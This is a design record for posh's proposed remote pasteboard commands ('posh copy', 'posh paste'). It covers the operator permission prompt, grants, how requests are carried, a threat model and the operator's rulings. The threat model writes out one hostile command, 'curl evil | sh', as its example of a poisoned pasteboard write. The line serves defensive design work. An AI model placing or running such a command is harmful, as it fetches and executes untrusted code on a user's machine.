---
status: proposed
date: 2026-12-24
promotion-criteria: "DESIGN ONLY (posh#269). Nothing here is built. To
  `experimental`: the commit that lands the first working version, groomed
  from this record (posh#272). The operator ruled on its seven questions on
  2026-12-26 (all recommendations accepted)."
---

# Remote pasteboard tool (`posh copy`, `posh paste`) with a permission prompt

## Problem Statement

A program on a remote host often holds text the operator wants on the machine
they are sitting at: a command, a link, a commit id. Today the operator
selects it with the mouse. The other way round is the same: text on the local
pasteboard has to be pasted by hand into the remote session.

posh already owns an encrypted, roaming connection between the two machines.
It should carry this too. But the pasteboard is sensitive. It may hold a
password. A text written to it may be a command the operator later pastes
into a shell. So the remote side must not get it without the operator's say.

User stories (from posh#269):

1. *As the operator, a program or an agent session on the remote host can put
   text on my local machine's pasteboard through posh, and read from it, so
   that I copy a command or a link out of a remote session without selecting
   it by hand.*
2. *As the operator, I am asked before a remote program reads or writes my
   pasteboard, in a prompt in my local posh client that I answer from the
   keyboard, so that a remote host never gets my clipboard without my say.*

Words used below. The **local machine** is where the posh client runs and
where the operator sits. The **remote host** is where the session's programs
run. The **viewport** is one running posh client drawing one session on the
operator's terminal. The **mux endpoint** is the local mux daemon that owns the
roaming connection to one host (FDR 0014); where "the endpoint" does
something below, it is this daemon. A **sink endpoint** is something else:
the name of the thing a request reads or writes. Here there is one,
`pasteboard`, and it is always written as an argument (`<endpoint>`) or by
its name.

## What exists today, and why it is not enough

posh already forwards **OSC 52 writes**. A remote program prints
`ESC ] 52 ; c ; <base64> ESC \` to its terminal; posh's terminal model stores
it; the next frame makes the local client print the same sequence to the real
terminal, which sets the pasteboard (`posh-proto/src/display.rs`, "Remote OSC
52 copy"). This was checked in the code for this record. It falls short in
five ways:

| Gap | Detail |
|---|---|
| No consent | Any program that can write to the session's terminal sets the local pasteboard. Nobody is asked. Nothing is shown. |
| No read | An OSC 52 *query* is answered by posh's own model with what the remote last wrote. It never reaches the local pasteboard (`posh-term/src/osc.rs`). Most terminals also refuse real OSC 52 reads by default. |
| Needs a terminal | A tool call of an agent, an MCP server or a cron job has no session terminal to print to. |
| No answer | The program cannot learn whether the write worked. Many terminals drop OSC 52 silently. |
| Rides the screen state | The payload is a field of every frame's state, not a stream. It is last-writer-wins and has no size rule of its own (the parser's 4 MiB cap is the only bound). |

## Interface

### On the remote host: two commands

    posh copy  [--label TEXT]            # stdin  -> the local pasteboard
    posh paste [--label TEXT]            # the local pasteboard -> stdout

- `posh copy` reads all of stdin (at most 1 MiB, UTF-8 text), asks the local
  machine to put it on the pasteboard, waits for the answer, and exits.
- `posh paste` asks the local machine for the pasteboard's text, waits, and
  writes it to stdout.
- `--label` is a short note shown in the prompt ("link to the build log").
  The remote side writes it, so the prompt marks it as the remote's words.
- Both work with no terminal: from a script, an agent's tool call, a cron job.
- Both are the pasteboard case of one generic verb pair, `posh sink write
  <endpoint>` and `posh sink read <endpoint>`, where the endpoint is
  `pasteboard`. Part 2 of posh#269 adds more endpoints to the same verbs.
  (The names were ruled under Q5.)

Exit status and the one line on stderr:

| Exit | Meaning | stderr example |
|---|---|---|
| 0 | done | (nothing) |
| 1 | the operator said no, or nobody answered | `posh: paste refused: denied by the operator` |
| 2 | bad usage, or the input is too large or not text | `posh: copy: stdin is 2.1 MiB; the limit is 1 MiB` |
| 3 | not available | `posh: paste unavailable: no posh client is attached to this host to ask` |

Every refusal names what to do next where there is something to do (see
"What the remote side learns").

### What is NOT a new surface

- **No socket API for other programs.** The commands talk to a unix socket
  under posh's base directory (`<base>/sink/sock`), as `ssh` talks to
  `SSH_AUTH_SOCK`. Its protocol is posh's own and may change; the command is
  the contract.
- **No MCP tool in posh.** An agent reaches this through the command. A moxin
  that wraps `posh copy` and `posh paste` gives agents an MCP tool from the
  same definition; that belongs to moxy and is filed there when the feature
  is implemented, not designed here.

### On the local machine: a banner, then a prompt

When a request arrives, the viewport shows one banner line. It does **not**
take the keyboard:

    box:dev asks to WRITE your pasteboard (61 bytes) - Ctrl-^ to answer (27 s)

`Ctrl-^` (the command-palette key, FDR 0009) opens the prompt. This is the
shape `posh modal` already uses for its restart countdown.

The prompt for a **write**:

    ╔═ Pasteboard: WRITE ══════════════════════════════════════╗
    ║ box wants to put text on THIS machine's pasteboard.      ║
    ║                                                          ║
    ║ host      box            (posh 0.4.4+2a04bc5)            ║
    ║ box says  session dev, program "claude", label           ║
    ║           "push command"                                 ║
    ║ size      61 bytes, 1 line, ends with a newline          ║
    ║ ! pasted into a shell, a text that ends with a newline   ║
    ║   runs at once                                           ║
    ║ text      git push origin ready-alder␤                   ║
    ║                                                          ║
    ║ / _                                                      ║
    ║ > Deny                                                   ║
    ║   Allow once                                             ║
    ║   Allow writes from box until I detach                   ║
    ║   Deny, and stop asking until I detach                   ║
    ║   Show the whole text                                    ║
    ╚══════════════════════════════ 24 s left · Esc: not now ══╝

The prompt for a **read**:

    ╔═ Pasteboard: READ ═══════════════════════════════════════╗
    ║ box wants to READ THIS machine's pasteboard.             ║
    ║ After you allow it, box has the text. That cannot be     ║
    ║ undone.                                                  ║
    ║                                                          ║
    ║ host      box            (posh 0.4.4+2a04bc5)            ║
    ║ box says  session dev, program "claude", label           ║
    ║           "paste the token"                              ║
    ║ holds     text, 24 bytes, 1 line (not shown)             ║
    ║                                                          ║
    ║ / _                                                      ║
    ║ > Deny                                                   ║
    ║   Allow once                                             ║
    ║   Deny, and stop asking until I detach                   ║
    ║   Show what would be sent                                ║
    ╚══════════════════════════════ 24 s left · Esc: not now ══╝

Rules of the prompt:

- **Deny is the first row and the selected one.** `Enter` on a prompt the
  operator did not read denies.
- **What posh knows and what the remote claims are separate lines.** posh
  knows the host (the connection is authenticated) and its build. The
  session name, the program name and the label come from the remote host and
  are shown under "box says".
- **A write shows the text.** At most 6 lines, cut to the panel's width.
  Control characters are drawn as visible marks (`␤` for a newline, `␛` for
  escape), never sent to the terminal raw. *Show the whole text* opens the
  full text in the scrollable dialog view and comes back to the prompt.
- **A read does not show the text.** The prompt may be recorded (FDR 0018)
  or seen over a shoulder. It shows the size and the line count. *Show what
  would be sent* reveals it on request.
- **A read that looks like a password is flagged.** If the pasteboard carries
  a password manager's "concealed" mark, the prompt says so in a warning
  line, and *Allow once* asks a second time. (macOS only, through `tacky
  paste --list`; see Limitations.)
- **It fits one screen** and never scrolls: at most 24 rows with the full
  6-line preview (the drawing above shows one line of text in 18 rows). On a
  shorter terminal the preview gives up lines first.
- **`Esc` is "not now".** The prompt closes, the banner stays, the clock
  keeps running.

### What a grant covers

| Choice | Covers | Ends |
|---|---|---|
| Allow once | this one request, this exact text | at once |
| Allow writes from box until I detach | every later **write** from the same host, each at most 64 KiB | when this viewport detaches or exits |
| Deny | this one request | at once |
| Deny, and stop asking until I detach | every later request of the same kind (read or write) from the same host is refused without a prompt | when this viewport detaches or exits |

- There is **no standing grant for reads**, and no grant that outlives the
  viewport. (Ruled under Q3.)
- A grant is **per host, not per program or per session.** The program and
  session names are the remote host's claims. A compromised host can claim
  anything, so a grant "for this program" would promise something posh
  cannot check.
- Every write done under a standing grant is still **announced** in the
  banner, like a forwarded-agent signature (FDR 0004): `box wrote 61 bytes to
  your pasteboard`. A write above 64 KiB asks again.
- Grants live in the viewport process. They are never written to disk.

### When nobody answers

- The clock is **30 seconds** from the banner's first paint. Then the request
  is refused as "nobody answered".
- If **no viewport is attached** to that host, the request is refused at
  once. Nothing is queued for later.
- If the viewport **cannot draw a prompt** (the palette renderer is missing),
  the request is refused at once. posh never falls back to allowing.

### What the remote side learns

One of these, as the exit status and one line:

| Reason on stderr | Exit | When |
|---|---|---|
| `denied by the operator` | 1 | Deny |
| `nobody answered within 30 s` | 1 | the clock ran out |
| `refused: the operator asked not to be asked again from this host` | 1 | after "stop asking" |
| `busy: too many pasteboard requests right now; try again` | 1 | flood bound, or the short pause after a Deny (below) |
| `no posh client is attached to this host to ask` | 3 | no viewport |
| `this connection does not offer the pasteboard (the operator's posh is older, or the feature is switched off)` | 3 | no socket: an old client, or `POSH_PASTEBOARD=off` on either side |
| `reads are switched off on the operator's machine` | 3 | `posh paste` under the default `POSH_PASTEBOARD=write` |
| `too large: the limit is 1 MiB` | 3 | the local machine refused the size |
| `the operator's posh does not know this request` | 3 | a newer remote asked for something this client does not have |
| `the pasteboard holds no text` | 3 | read of an image or an empty pasteboard |
| `the local pasteboard tool failed: <its error>` | 3 | the helper exited non-zero |

The remote learns nothing about the pasteboard's content or size on a
refusal. It does learn whether somebody was at the keyboard (denied versus
nobody answered). (Ruled under Q7.)

### Levers

| Lever | Where | Proposed default | Effect |
|---|---|---|---|
| `POSH_PASTEBOARD` | local machine | `write` (Q1) | `off`: refuse everything, advertise nothing. `write`: writes are prompted, reads refused. `read-write`: both prompted. |
| `POSH_PASTEBOARD=off` | remote host | unset | The remote peer does not create the socket. The commands fail with exit 3. Read at each connect, so it needs no deploy. |
| `POSH_COPY_CMD`, `POSH_PASTE_CMD` | local machine | auto (Q6) | The program that sets or reads the pasteboard. |
| `POSH_PASTEBOARD_TIMEOUT` | local machine | `30` | Seconds until "nobody answered". |
| `POSH_OSC52` | local machine | under the grants (Q4) | By default an OSC 52 write from a host goes under the same grants and prompt. One setting restores today's silent forwarding; its value names are for the implementing issue. |

## Examples

Copy a command out of a remote session, from a script with no terminal:

    box$ echo "git push origin ready-alder" | posh copy --label "push command"
    (the operator sees the banner, presses Ctrl-^, picks "Allow once")
    box$ echo $?
    0

An agent's tool hands the operator a link, and the operator had already
picked "Allow writes from box until I detach":

    box$ printf %s "$BUILD_URL" | posh copy
    (no prompt; the banner says: box wrote 58 bytes to your pasteboard)

Read the pasteboard into a file on the remote host:

    box$ posh paste > notes.txt
    posh: paste refused: denied by the operator
    box$ echo $?
    1

Nobody is attached:

    box$ date | posh copy
    posh: copy unavailable: no posh client is attached to this host to ask
    box$ echo $?
    3

## How it is carried

```plantuml
@startuml
title Where each piece runs
skinparam componentStyle rectangle
node "remote host (box)" {
  [posh copy / posh paste] as tool
  [posh-server mux\n(remote peer)] as peer
  tool --> peer : unix socket\n<base>/sink/sock
}
node "local machine" {
  [mux endpoint\n(local daemon)] as ep
  [viewport\n(posh client on the tty)] as vp
  [palette renderer] as pal
  [pasteboard helper\n(tacky, pbcopy, wl-copy)] as helper
  ep --> vp : ask / answer\n(local socket)
  vp --> pal : banner, prompt
  vp --> helper : only after Allow
}
peer ==> ep : one roaming UDP connection\na "sink" channel per request\n(RFC 0018)
@enduml
```

A write, step by step:

```plantuml
@startuml
title posh copy: the path of one write
actor Operator
participant "posh copy\n(remote)" as tool
participant "posh-server mux\n(remote)" as peer
participant "mux endpoint\n(local)" as ep
participant "viewport\n(local)" as vp
participant "pasteboard\nhelper" as pb

tool -> peer : connect; header (write, pasteboard, label) + text
peer -> ep : sink channel OPEN + text + EOF
ep -> ep : checks: feature on? a viewport attached?\nunder the size limit? fewer than 4 waiting?
ep -> vp : ask (id, write, labels, text)
vp -> Operator : banner (keyboard not taken)
Operator -> vp : Ctrl-^
vp -> Operator : prompt, Deny selected
alt Allow once
  Operator -> vp : Allow once
  vp -> pb : set the pasteboard to exactly the text shown
  pb --> vp : exit 0
  vp -> ep : answer (id, done)
  ep -> peer : status OK + EOF
  peer -> tool : OK
  tool -> tool : exit 0
else Deny, or 30 s pass
  vp -> ep : answer (id, denied | nobody answered)
  ep -> peer : FAIL + reason
  peer -> tool : reason
  tool -> tool : exit 1, reason on stderr
end
@enduml
```

A read differs in one place: the text travels the other way, and only after
the answer.

```plantuml
@startuml
title posh paste: the path of one read
actor Operator
participant "posh paste\n(remote)" as tool
participant "posh-server mux\n(remote)" as peer
participant "mux endpoint\n(local)" as ep
participant "viewport\n(local)" as vp
participant "pasteboard\nhelper" as pb

tool -> peer : connect; header (read, pasteboard, label)
peer -> ep : sink channel OPEN + EOF (no data)
ep -> vp : ask (id, read, labels)
vp -> pb : what is there? (type and size only)
vp -> Operator : banner, then prompt on Ctrl-^
Operator -> vp : Allow once
vp -> pb : read the text
vp -> ep : answer (id, done, text)
ep -> peer : text + EOF
peer -> tool : text
tool -> tool : write to stdout, exit 0
@enduml
```

In words:

- **The remote peer owns the socket.** `posh-server mux`, the remote half of
  the endpoint's connection, creates `<base>/sink/` (mode `0700`) and binds
  the socket there, the way it binds the forwarded agent's socket. Each
  connection to it becomes one `sink` channel that the **server** opens
  toward the client (RFC 0018). It is not the session daemon: a request does
  not need to come from inside a session.
- **The endpoint is the gate.** It refuses what can be refused without a
  human: the feature is off, no viewport is attached, the text is too large
  or not UTF-8, too many requests wait.
- **The viewport asks and acts.** The endpoint sends the request to one
  viewport over the local socket that viewport already holds to it (a new
  message pair beside `ForwardNotice`). It picks the viewport attached to the
  session the remote named; failing that, the viewport that last saw a key
  press. The viewport draws the banner and the prompt, holds the grants, and
  runs the pasteboard helper. It is the right process for that: it sits on
  the operator's terminal and in the operator's login session, and it dies
  when the operator detaches, which ends the grants with it.
- **Service needs an attached viewport**, as agent forwarding needs a session
  (FDR 0014). A `posh -N -L` invocation alone (FDR 0023) is not a viewport:
  requests are refused.
- **Two client machines, one remote host:** each endpoint's peer binds its
  own socket and `sink/sock` points at the one whose client was active last,
  the rule the agent socket already uses (FDR 0014, with its known wart
  posh#267).
- **Roaming** is the connection's. A request that is waiting when the network
  changes is still waiting afterwards. A request does **not** survive a
  rebuilt connection (the remote peer died): the command fails with exit 3.

### The local pasteboard helper

The viewport sets and reads the pasteboard by running a program, not by
printing OSC 52 (ruled under Q6):

| Platform | Write | Read | "Concealed" check |
|---|---|---|---|
| macOS | `tacky copy -i public.utf8-plain-text -` if `tacky` is on `PATH`, else `pbcopy` | `tacky paste -u public.utf8-plain-text`, else `pbpaste` | `tacky paste --list` shows `org.nspasteboard.ConcealedType` |
| Linux, Wayland | `wl-copy` | `wl-paste --no-newline` | none |
| Linux, X11 | `xclip -selection clipboard` | `xclip -selection clipboard -o` | none |
| none found, or the client is itself inside an ssh or posh session | OSC 52 to the terminal | refused: "no pasteboard tool on the client" | none |

`tacky` is the operator's own pasteboard tool and is preferred where present.
Its two commands above are from its README; they were **not run** for this
record (there is no macOS machine in this session, and no tacky session was
live to ask). The concealed-type name is the nspasteboard.org convention and
is also unverified here.

A helper is used because it gives an exit status. posh can then tell the
remote program the truth about a write. OSC 52 can be dropped by the
terminal without a sign.

## Threat model

The assets are the local pasteboard's content (it may be a secret) and what
the operator later pastes from it (it may be run as a command). The feature
adds one new power to the remote host: to *ask*. Enforcement is on the local
machine, the side whose pasteboard is exposed. Nothing the remote host says
is trusted.

| # | Threat | What the design does |
|---|---|---|
| 1 | **A compromised remote host** asks for the pasteboard, lies about who asks. | Every read is prompted; nothing on the remote side can skip the prompt, because the grant is held and checked locally. The prompt separates what posh knows (the host) from what the host claims. Grants are per host only. **Not solved:** if the operator allows it, the host has the text. |
| 2 | **An agent floods prompts** to wear the operator down or to block their work. | The banner never takes the keyboard. One request is shown at a time; at most 4 wait per host; more are refused as `busy` at once. After a Deny, the same host cannot raise a new prompt for 10 s. "Deny, and stop asking" silences the host for the life of the viewport. Counters record it. |
| 3 | **A paste carries a secret:** an allowed read hands over more than the operator thought. | The read prompt states the size and line count, offers *Show what would be sent*, and says plainly that it cannot be undone. No standing read grant exists. **Not solved:** posh cannot know that a text is a secret. |
| 4 | **A read right after the operator copied a password.** | The same prompt, plus the concealed-mark warning and second confirmation on macOS. With the ruled default (Q1) reads are off until the operator turns them on. **Not solved** on Linux, or for a password copied by hand from a page: there is no mark to read. |
| 5 | **A poisoned write:** the remote puts `curl evil \| sh` plus a newline on the pasteboard, and the operator pastes it later. | The write prompt shows the text with control characters visible and warns about a trailing newline and about escape characters. Under a standing grant each write is announced in the banner and is at most 64 KiB. **Not solved:** an operator who allows without reading. |
| 6 | **Stolen keystrokes:** the prompt appears while the operator types, and a key meant for the shell answers it. | The banner takes no keys. The prompt opens only on `Ctrl-^`. Deny is selected. |
| 7 | **A painted fake:** the remote host draws a look-alike prompt inside the session. | A fake cannot grant anything: only the local client's own prompt, opened by `Ctrl-^`, produces an answer. A fake can only fool the operator into *thinking* they answered. The real prompt has the palette's border and greys the session behind it. **Partly solved.** |
| 8 | **The silent OSC 52 path stays open:** a program that is denied just prints OSC 52 instead. | Today this bypasses everything for writes. The ruling on Q4 puts it under the same grants, built in the same change as the feature. A build that ships the feature without it has a write prompt that is a courtesy, not a boundary. Stated plainly. |
| 9 | **Another user on the remote host** uses the socket. | The socket's directory is `0700`. Root on the remote host is threat 1. Any process of the operator's own account there may ask; that is the feature. |
| 10 | **A process on the local machine** asks the endpoint. | Out of scope: such a process can already read the pasteboard itself. |
| 11 | **Content leaks into logs or recordings.** | Logs and counters carry sizes and verdicts, never text. A read prompt shows no text unless asked. A write's text is shown, and a viewport recording (FDR 0018) will hold it; the remote host already had it. |
| 12 | **Memory exhaustion** by huge or many requests. | 1 MiB per request, 4 waiting requests per host, both refused before buffering more (RFC 0018 §6). |
| 13 | **A stale grant** outlives the operator's attention. | Grants die with the viewport. There is no grant on disk and none per connection. |

## Approaches compared

| | A. OSC 52 through the terminal | B. Through the session daemon, as frame extras | C. A forwarded socket and a new channel kind (**recommended**) | D. A remote TCP forward to a local clipboard service |
|---|---|---|---|---|
| How | Keep today's path; add query pass-through (RFC 0010 style) | The tool talks to the session's daemon (as `posh modal` does); request and text ride on frames to the attached viewer | The tool talks to a socket of the remote mux peer; one `sink` channel per request to the endpoint; the endpoint asks a viewport | `posh -R` to a small local daemon |
| Works with no terminal | no | yes | yes | yes |
| Read | only if the real terminal allows OSC 52 reads; most do not | yes | yes | yes |
| Prompt | the terminal's own, if any; posh could add one for writes only | yes, in the exact viewport of that session | yes; the endpoint picks the viewport | none without building one into the local daemon |
| Tells the program the outcome | no | yes | yes | yes |
| Payload | in the screen state | frame extras are small state entries, not a stream; a 1 MiB text needs the chunking the agent path was moved *off* (RFC 0011 §5) | a flow-controlled stream; the RFC 0017 engine reused | a TCP stream |
| Needs a session | yes | yes: the caller must be in a session, and the session daemon starts to broker pasteboard text | no | no |
| New wire | none | two capability ids, a session-socket verb, and the same again on every transport variant (frames, relay, Architecture A) | one channel kind, one capability id, one local message pair | `-R` is not built (posh#265) |
| Generalises to part 2 (other endpoints) | no | poorly: endpoints are not tied to a session | yes: the endpoint name is a field | no |

Reasons for C:

1. **It is the shape posh already has twice.** The agent socket and the TCP
   forward are both "a socket on one side, a channel per connection, the mux
   endpoint in the middle". The stream engine, the reconnect, the bounds and
   the tests of posh#264 are reused, not rebuilt.
2. **The enforcement point is the endpoint and the viewport,** on the local
   machine, in one place for every caller. In B the prompt logic would live
   in each client loop and each transport variant, and two of those are being
   retired (ADR 0007).
3. **It does not need a session on the calling side.** An agent's tool call
   or a cron job can ask. It still needs a viewport on the answering side.
4. **Part 2 is the same channel with another endpoint name.**

What C costs: the endpoint must pick a viewport (B gets that for free), and
it inherits the agent socket's two-client-machines election. A keeps working
for queries as it does today; its writes go under the grants (Q4).

`posh modal` (the experimental app-raised countdown) is prior art for the
banner-then-`Ctrl-^` flow and for "the first answer wins, no viewer answers
at once". It goes through the session daemon and is offered to local viewers
only, so its carriage is not reused; its interaction design is.

## Questions the operator ruled on

Each was the operator's to decide. They were posted through setlist on
posh#269 on 2026-12-24.

**Ruled 2026-12-26** (ledger `r-3ca59d`, posh#269), in the operator's words:
"Selected option 1: Accept the record and all seven recommendations as
written". So for every question below, the option named in its
"Recommendation" line is the ruling. The rest of this record was written as
if each recommendation held, so the ruling changed no other text. The
options not chosen stay here as the record of what was weighed.

**Q1. What is served by default on the local machine?**
- Option 1: nothing, until `POSH_PASTEBOARD` is set.
- Option 2: writes are served (each prompted); reads need `POSH_PASTEBOARD=read-write`.
- Option 3: reads and writes are both served, each prompted.
- Recommendation: Option 2. A write can be undone by copying something else.
  A read cannot be taken back, so it starts narrow.

**Q2. How does the prompt appear?**
- Option 1: it opens at once and takes the keyboard.
- Option 2: a banner appears; the prompt opens when the operator presses `Ctrl-^`.
- Recommendation: Option 2. It cannot steal a keystroke, a flood costs one
  banner line, and `posh modal` already works this way.

**Q3. What may a grant cover?**
- Option 1: one request only, for reads and for writes.
- Option 2: one request, or all writes from the host until the viewport detaches; reads are always one request.
- Option 3: one request, or everything from the host until the viewport detaches, for reads and for writes.
- Recommendation: Option 2. Editors copy often, so writes need a standing
  grant to be usable. A standing read grant is a remote host reading every
  password copied for the rest of the day.

**Q4. What happens to today's silent OSC 52 write path?**
- Option 1: it stays as it is.
- Option 2: it goes under the same policy: an OSC 52 write from a host is forwarded only under a write grant, and otherwise raises the same banner and prompt; a lever restores today's behaviour.
- Option 3: it is switched off, and programs must use `posh copy`.
- Recommendation: Option 2, built in the same change as the feature. With
  Option 1 the write prompt can be walked around (threat 8). Option 3 breaks
  editors that yank through OSC 52.

**Q5. What are the commands called?**
- Option 1: `posh copy` and `posh paste` only.
- Option 2: `posh sink write <endpoint>` and `posh sink read <endpoint>` only.
- Option 3: the generic pair of Option 2, with `posh copy` and `posh paste` as short names for the `pasteboard` endpoint.
- Recommendation: Option 3. One generic verb pair carries part 2; the short
  names are what a hand types.

**Q6. How does the local machine touch the pasteboard?**
- Option 1: OSC 52 to the terminal for writes; a helper program for reads.
- Option 2: a helper program for both (`tacky` first, then the platform's tool); OSC 52 for writes only where no helper applies.
- Recommendation: Option 2. A helper reports failure, so the remote program
  is told the truth; and `tacky` is our own tool.

**Q7. How much does a refusal tell the remote program?**
- Option 1: one word, "refused", for every case.
- Option 2: the distinct reasons listed under "What the remote side learns".
- Recommendation: Option 2. The reasons name the fix (attach a client, turn
  the feature on). They leak only whether someone was at the keyboard.

## Limitations

- **Plain UTF-8 text only,** at most 1 MiB. Images, files and rich text are
  out. They would fit as a `type` field in the request (RFC 0018 §3 reserves
  it) and, on macOS, as `tacky`'s UTI argument.
- **The clipboard only,** not the X11 primary selection.
- **The concealed-password check is macOS only** and depends on the program
  that copied the password setting the mark.
- **Nested posh** (a session on `box` that runs `posh box2`): a request from
  `box2` is answered by the client on `box`, whose "pasteboard" is `box`'s.
  The helper table sends such a write on as OSC 52, which reaches the
  operator's terminal through the outer session (and through Q4's policy
  there). A nested read is refused. Chaining requests hop by hop is not
  designed here.
- **The session-attach client on a session without frames** has no palette
  (FDR 0009 Limitations) and so refuses every request.
- **posh cannot prove the remote program's identity.** See "What a grant
  covers".
- **Requests need the mux endpoint,** like TCP forwards (FDR 0023). With
  `POSH_MUX=0` the feature is absent and the commands exit 3.

## What it would measure

posh sends no metrics to a collector today. On the surfaces that exist:

- `posh mux ls --raw`: `sink_asked=`, `sink_granted=`, `sink_denied=`,
  `sink_timed_out=`, `sink_refused_auto=` (busy, muted, off, too large),
  `sink_rx=` and `sink_tx=` (bytes written to and read from the pasteboard),
  each per endpoint name.
- The endpoint's log: one line per request with the host, the claimed
  session and program, the direction, the size and the verdict. Never text.
- The viewport's banner: every write done under a standing grant.
- The remote peer's status line: `sink=` (served or not) and `sink_channels=`.

## Rollback

`POSH_PASTEBOARD=off` on the local machine: nothing is advertised, every
request is refused, no socket is created on the remote host at the next
connect. `POSH_OSC52` restores the old silent OSC 52 write path (Q4).
Neither needs a deploy.

## More Information

- **RFC 0018** (`docs/rfcs/0018-sink-channels.md`): the proposed wire
  contract.
- **FDR 0004, FDR 0014:** agent forwarding; the socket-plus-channel shape,
  the per-request notice and the "needs a session" rule this design copies.
- **FDR 0023, RFC 0017** (posh#264): the stream engine and the mux IPC this
  design reuses.
- **FDR 0009, RFC 0005:** the palette and its control protocol; the prompt is
  a palette view.
- **FDR 0022:** session confinement. It guards the *session's* socket. The
  sink socket is a different socket and is meant to be reachable by agent
  sessions; the prompt on the local machine is its control.
- **ajour(7), piggy-acts(7):** the fleet's permission vocabulary. This
  design uses its words in the same sense: a request is *asked* (`perm=ask`),
  a grant only *narrows* over time (it ends, it never widens), and the prompt
  follows the one-screen, fixed-order rule of the card prompt. It does not
  use signed acts: a pasteboard grant is a keypress by the operator at their
  own terminal, valid for minutes. Whether a standing grant should one day be
  an act is left to part 2, where endpoints carry credentials.
- **posh#269:** the request. Part 2 (named endpoints) is a second record.
- Side finding, unverified, filed as posh#270: under the mux endpoint the
  per-request agent notice may not reach the viewport. The message pair of
  RFC 0018 §9 is the plumbing it would need.
